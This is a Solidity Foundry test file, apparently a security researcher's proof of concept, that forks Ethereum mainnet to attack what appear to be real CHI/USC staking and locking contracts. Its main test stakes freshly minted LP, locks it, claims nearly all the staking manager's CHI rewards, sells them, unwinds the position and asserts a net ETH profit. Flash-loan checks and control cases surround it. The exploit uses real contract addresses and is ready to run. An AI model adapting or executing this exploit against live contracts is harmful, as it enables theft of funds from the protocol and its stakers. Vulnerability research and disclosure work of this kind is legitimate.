// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function transfer(address,uint256) external returns (bool);
    function approve(address,uint256) external returns (bool);
}
interface IWETH is IERC20 { function deposit() external payable; function withdraw(uint256) external; }
interface IUniV2Pair is IERC20 {
    function token0() external view returns (address);
    function token1() external view returns (address);
    function getReserves() external view returns (uint112,uint112,uint32);
    function mint(address) external returns (uint256);
    function burn(address) external returns (uint256,uint256);
    function sync() external;
}
interface IUniV2Router {
    function swapExactETHForTokens(uint,address[] calldata,address,uint) external payable returns (uint[] memory);
    function swapExactTokensForETH(uint,uint,address[] calldata,address,uint) external returns (uint[] memory);
    function removeLiquidityETH(address,uint,uint,uint,address,uint) external returns (uint,uint);
}
interface IStakingManager {
    function stake(address,uint256,address) external;
    function unstake(address,uint256,address) external;
    function claimRewards(address,address) external;
    function getStakedToken(address) external view returns (address);
    function getUserStakedBalance(address,address) external view returns (uint256);
    function getRewardTokenData(address,address) external view returns (uint256,uint256);
    function getRewardTokenConfig(address,address) external view returns (uint256,uint256,uint256);
    function REWARD_PER_STAKED_TOKEN_BASE() external view returns (uint256);
}
interface ILockingManager {
    function lock(uint256,uint256) external;
    function withdrawAllUnlockedPositions() external;
    function getUserBalance(address) external view returns (uint256);
    function currentEpoch() external view returns (uint256);
    function epochStartTime() external view returns (uint256);
    function epochDuration() external view returns (uint256);
}
interface IAavePool {
    function flashLoanSimple(address receiverAddress, address asset, uint256 amount, bytes calldata params, uint16 referralCode) external;
}

contract ChiFreshTest is Test {
    address constant USC = 0x38547D918b9645F2D94336B6b61AEB08053E142c;
    address constant CHI = 0x3b21418081528845a6DF4e970bD2185545b712ba;
    address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
    address constant LP_USC = 0x88d1fFB9F94Fc881ea0D83Dddcdb196EE9DA8739;
    address constant LP_CHI = 0x9f93F419d0267877247A39b4eb6b2775AbAC6bdc;
    address constant STLP_USC = 0x044bCdf7deA1a825B7be24573b738462a4FE9D3f;
    address constant STLP_CHI = 0x8f3871fD26Ac117f6E3D55E5f98E627Ca5d5e581;
    address constant SM = 0x1402452D1FF1066AcB48Aa2d5E4c0Ca81a8a6B16;
    address constant LM_USC = 0x06Ad9F7DCF8DB10B1a39168e32ace2425a1F88aE;
    address constant LM_CHI = 0x371a13Db03e929944AD61530F5bfc7a86cF98ff5;
    address constant ROUTER = 0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D;
    address constant AAVE_POOL = 0x87870Bca3F3fD6335C3F4ce8392D69350B4fA4E2;

    uint256 flashSeed = 0.00002 ether;
    uint256 flashOwed;

    function setUp() public {
        vm.createSelectFork(vm.envString("FORK_RPC"), 26702442);
    }

    receive() external payable {}

    function executeOperation(address asset, uint256 amount, uint256 premium, address initiator, bytes calldata) external returns (bool) {
        require(msg.sender == AAVE_POOL && initiator == address(this), "auth");
        require(asset == WETH, "asset");
        flashOwed = amount + premium;
        emit log_named_uint("aave flash amount", amount);
        emit log_named_uint("aave flash premium", premium);
        emit log_named_uint("aave flash owed", flashOwed);
        require(IERC20(WETH).approve(AAVE_POOL, flashOwed), "approve");
        return true;
    }

    function test_aave_flashloan_live_003_weth() public {
        // seed only fee; flashloan 0.03 WETH and repay same tx -> proves live lender/fee
        IWETH(WETH).deposit{value: 0.00002 ether}();
        IAavePool(AAVE_POOL).flashLoanSimple(address(this), WETH, 0.03 ether, "", 0);
        assertGe(IERC20(WETH).balanceOf(address(this)), 0);
        emit log_named_uint("premium_003weth", flashOwed - 0.03 ether);
        emit log_named_uint("weth_after_repay", IERC20(WETH).balanceOf(address(this)));
    }

    function test_pinned_state_fresh() public {
        assertEq(block.chainid, 1);
        assertEq(block.number, 26702442);
        (uint256 R, uint256 lastUpd) = IStakingManager(SM).getRewardTokenData(LP_USC, CHI);
        (uint256 RC, ) = IStakingManager(SM).getRewardTokenData(LP_CHI, CHI);
        emit log_named_uint("SM CHI", IERC20(CHI).balanceOf(SM));
        emit log_named_uint("R_USC", R);
        emit log_named_uint("lastUpd_USC", lastUpd);
        emit log_named_uint("R_CHI_pool", RC);
        emit log_named_uint("LP_USC_in_SM", IERC20(LP_USC).balanceOf(SM));
        emit log_named_uint("LP_USC_TS", IERC20(LP_USC).totalSupply());
        (uint112 r0, uint112 r1,) = IUniV2Pair(LP_USC).getReserves();
        emit log_named_uint("LP_USC_res0", r0);
        emit log_named_uint("LP_USC_res1", r1);
        (uint112 c0, uint112 c1,) = IUniV2Pair(LP_CHI).getReserves();
        emit log_named_uint("LP_CHI_res0", c0);
        emit log_named_uint("LP_CHI_res1", c1);
        emit log_named_uint("LM_USC currentEpoch(storage)", ILockingManager(LM_USC).currentEpoch());
        emit log_named_uint("epochStart", ILockingManager(LM_USC).epochStartTime());
        emit log_named_uint("epochDuration", ILockingManager(LM_USC).epochDuration());
        emit log_named_uint("block.timestamp", block.timestamp);
        assertEq(IERC20(LP_USC).balanceOf(SM) + 1000, IERC20(LP_USC).totalSupply());
    }

    function test_exploit_lpusc_fresh() public {
        address payable attacker = payable(address(0xA11CE));
        uint256 initial = 0.05 ether;
        vm.deal(attacker, initial);

        uint256 chiSM = IERC20(CHI).balanceOf(SM);
        (uint256 R,) = IStakingManager(SM).getRewardTokenData(LP_USC, CHI);
        uint256 base = IStakingManager(SM).REWARD_PER_STAKED_TOKEN_BASE();
        uint256 V = chiSM * base / R; // Vmax
        emit log_named_uint("Vmax", V);
        assertLe(V * R / base, chiSM, "claim <= balance");

        (uint112 r0, uint112 r1,) = IUniV2Pair(LP_USC).getReserves();
        uint256 TS = IERC20(LP_USC).totalSupply();
        // token0 USC, token1 WETH (verify)
        assertEq(IUniV2Pair(LP_USC).token0(), USC);
        assertEq(IUniV2Pair(LP_USC).token1(), WETH);
        uint256 yMin = (V * uint256(r0) + (TS + V) - 1) / (TS + V);
        uint256 y = yMin + 1_000_000_000_000; // +1e12 wei USC margin
        uint256 xIn = (1000 * uint256(r1) * y) / (997 * (uint256(r0) - y)) + 1;
        emit log_named_uint("yMin USC", yMin);
        emit log_named_uint("ETH for USC swap", xIn);

        vm.startPrank(attacker);
        address[] memory path = new address[](2);
        path[0] = WETH; path[1] = USC;
        IUniV2Router(ROUTER).swapExactETHForTokens{value: xIn}(0, path, attacker, block.timestamp);
        uint256 uscGot = IERC20(USC).balanceOf(attacker);
        emit log_named_uint("USC bought", uscGot);
        (uint112 r0p, uint112 r1p,) = IUniV2Pair(LP_USC).getReserves();
        uint256 d1 = (uscGot * uint256(r1p) + uint256(r0p) - 1) / uint256(r0p);
        emit log_named_uint("WETH for LP", d1);
        IERC20(USC).transfer(LP_USC, uscGot);
        IWETH(WETH).deposit{value: d1}();
        IERC20(WETH).transfer(LP_USC, d1);
        uint256 liqMinted = IUniV2Pair(LP_USC).mint(attacker);
        emit log_named_uint("LP minted", liqMinted);
        emit log_named_uint("capital used wei", xIn + d1);
        assertGe(liqMinted, V, "minted >= V");

        IERC20(LP_USC).approve(SM, V);
        IStakingManager(SM).stake(LP_USC, V, attacker);
        assertEq(IERC20(STLP_USC).balanceOf(attacker), V);
        IERC20(STLP_USC).approve(LM_USC, V);
        ILockingManager(LM_USC).lock(V, 1);
        assertEq(IStakingManager(SM).getUserStakedBalance(attacker, LP_USC), V);
        uint256 chiBeforeClaim = IERC20(CHI).balanceOf(attacker);
        IStakingManager(SM).claimRewards(LP_USC, attacker);
        uint256 chiClaimed = IERC20(CHI).balanceOf(attacker) - chiBeforeClaim;
        emit log_named_uint("CHI claimed", chiClaimed);
        assertEq(chiClaimed, V * R / base);
        // sell all CHI
        IERC20(CHI).approve(ROUTER, chiClaimed);
        path[0] = CHI; path[1] = WETH;
        uint256 e0 = attacker.balance;
        IUniV2Router(ROUTER).swapExactTokensForETH(chiClaimed, 0, path, attacker, block.timestamp);
        emit log_named_uint("ETH from CHI sale", attacker.balance - e0);
        emit log_named_uint("SM CHI after", IERC20(CHI).balanceOf(SM));

        // unlock at epoch 747 start
        uint256 unlockTs = ILockingManager(LM_USC).epochStartTime() + 746 * ILockingManager(LM_USC).epochDuration();
        emit log_named_uint("unlockTs", unlockTs);
        vm.warp(unlockTs);
        vm.roll(block.number + 6500);
        ILockingManager(LM_USC).withdrawAllUnlockedPositions();
        assertEq(IERC20(STLP_USC).balanceOf(attacker), V, "stLP back");
        IStakingManager(SM).unstake(LP_USC, V, attacker);
        uint256 lpBal = IERC20(LP_USC).balanceOf(attacker);
        emit log_named_uint("LP after unstake", lpBal);
        IERC20(LP_USC).approve(ROUTER, lpBal);
        (uint256 uOut, uint256 wOut) = IUniV2Router(ROUTER).removeLiquidityETH(USC, lpBal, 0, 0, attacker, block.timestamp);
        emit log_named_uint("USC removed", uOut);
        emit log_named_uint("ETH removed", wOut);
        IERC20(USC).approve(ROUTER, uOut);
        path[0] = USC; path[1] = WETH;
        IUniV2Router(ROUTER).swapExactTokensForETH(uOut, 0, path, attacker, block.timestamp);
        vm.stopPrank();

        uint256 finalBal = attacker.balance;
        emit log_named_uint("initial ETH", initial);
        emit log_named_uint("final ETH", finalBal);
        if (finalBal >= initial) emit log_named_uint("net gain wei", finalBal - initial);
        else emit log_named_uint("net loss wei", initial - finalBal);
        assertGt(finalBal, initial, "net positive before gas");
    }

    function test_control_no_lock_zero() public {
        // Dossier control: fresh stake without lock has 0 claimable CHI
        address attacker = address(0xB0B);
        vm.deal(attacker, 1 ether);
        uint256 chiSM = IERC20(CHI).balanceOf(SM);
        (uint256 R,) = IStakingManager(SM).getRewardTokenData(LP_USC, CHI);
        uint256 base = IStakingManager(SM).REWARD_PER_STAKED_TOKEN_BASE();
        uint256 V = (chiSM * base / R) / 10;
        (uint112 r0, uint112 r1,) = IUniV2Pair(LP_USC).getReserves();
        uint256 TS = IERC20(LP_USC).totalSupply();
        uint256 y = (V * uint256(r0)) / (TS + V) + 1e12;
        uint256 xIn = (1000 * uint256(r1) * y) / (997 * (uint256(r0) - y)) + 1;
        vm.startPrank(attacker);
        address[] memory path = new address[](2);
        path[0] = WETH; path[1] = USC;
        IUniV2Router(ROUTER).swapExactETHForTokens{value: xIn}(0, path, attacker, block.timestamp);
        uint256 uscGot = IERC20(USC).balanceOf(attacker);
        (uint112 r0p, uint112 r1p,) = IUniV2Pair(LP_USC).getReserves();
        uint256 d1 = (uscGot * uint256(r1p)) / uint256(r0p) + 1;
        IERC20(USC).transfer(LP_USC, uscGot);
        IWETH(WETH).deposit{value: d1}();
        IERC20(WETH).transfer(LP_USC, d1);
        uint256 liq = IUniV2Pair(LP_USC).mint(attacker);
        uint256 stakeAmt = liq < V ? liq : V;
        IERC20(LP_USC).approve(SM, stakeAmt);
        IStakingManager(SM).stake(LP_USC, stakeAmt, attacker);
        uint256 before = IERC20(CHI).balanceOf(attacker);
        IStakingManager(SM).claimRewards(LP_USC, attacker);
        emit log_named_uint("control claimed", IERC20(CHI).balanceOf(attacker) - before);
        assertEq(IERC20(CHI).balanceOf(attacker) - before, 0, "normal fresh stake claim 0");
        vm.stopPrank();
    }

    function test_control_lpchi_lm_not_wired() public {
        // Negative control: LP_CHI staking pool has huge rewardPerStakedToken but its
        // LockingManager 0x371a is NOT wired in StakingManager (only LP_USC->0x06Ad was ever set).
        address attacker = address(0xCAFE);
        vm.deal(attacker, 1 ether);
        uint256 chiSM = IERC20(CHI).balanceOf(SM);
        (uint256 RC,) = IStakingManager(SM).getRewardTokenData(LP_CHI, CHI);
        uint256 base = IStakingManager(SM).REWARD_PER_STAKED_TOKEN_BASE();
        uint256 V = (chiSM * base / RC) / 100; // 1% of max
        (uint112 r0, uint112 r1,) = IUniV2Pair(LP_CHI).getReserves();
        uint256 TS = IERC20(LP_CHI).totalSupply();
        uint256 y = (V * uint256(r0)) / (TS + V) + 1e12;
        uint256 xIn = (1000 * uint256(r1) * y) / (997 * (uint256(r0) - y)) + 1;
        vm.startPrank(attacker);
        address[] memory path = new address[](2);
        path[0] = WETH; path[1] = CHI;
        IUniV2Router(ROUTER).swapExactETHForTokens{value: xIn}(0, path, attacker, block.timestamp);
        uint256 chiGot = IERC20(CHI).balanceOf(attacker);
        (uint112 r0p, uint112 r1p,) = IUniV2Pair(LP_CHI).getReserves();
        uint256 d1 = (chiGot * uint256(r1p)) / uint256(r0p) + 1;
        IERC20(CHI).transfer(LP_CHI, chiGot);
        IWETH(WETH).deposit{value: d1}();
        IERC20(WETH).transfer(LP_CHI, d1);
        uint256 liq = IUniV2Pair(LP_CHI).mint(attacker);
        uint256 stakeAmt = liq < V ? liq : V;
        IERC20(LP_CHI).approve(SM, stakeAmt);
        IStakingManager(SM).stake(LP_CHI, stakeAmt, attacker);
        IERC20(STLP_CHI).approve(LM_CHI, stakeAmt);
        ILockingManager(LM_CHI).lock(stakeAmt, 1);
        emit log_named_uint("LPCHI stake", stakeAmt);
        emit log_named_uint("SM effective LPCHI", IStakingManager(SM).getUserStakedBalance(attacker, LP_CHI));
        emit log_named_uint("LM_CHI user balance", ILockingManager(LM_CHI).getUserBalance(attacker));
        uint256 before = IERC20(CHI).balanceOf(attacker);
        IStakingManager(SM).claimRewards(LP_CHI, attacker);
        emit log_named_uint("LPCHI claimed after unrelated LM lock", IERC20(CHI).balanceOf(attacker) - before);
        vm.stopPrank();
    }
}
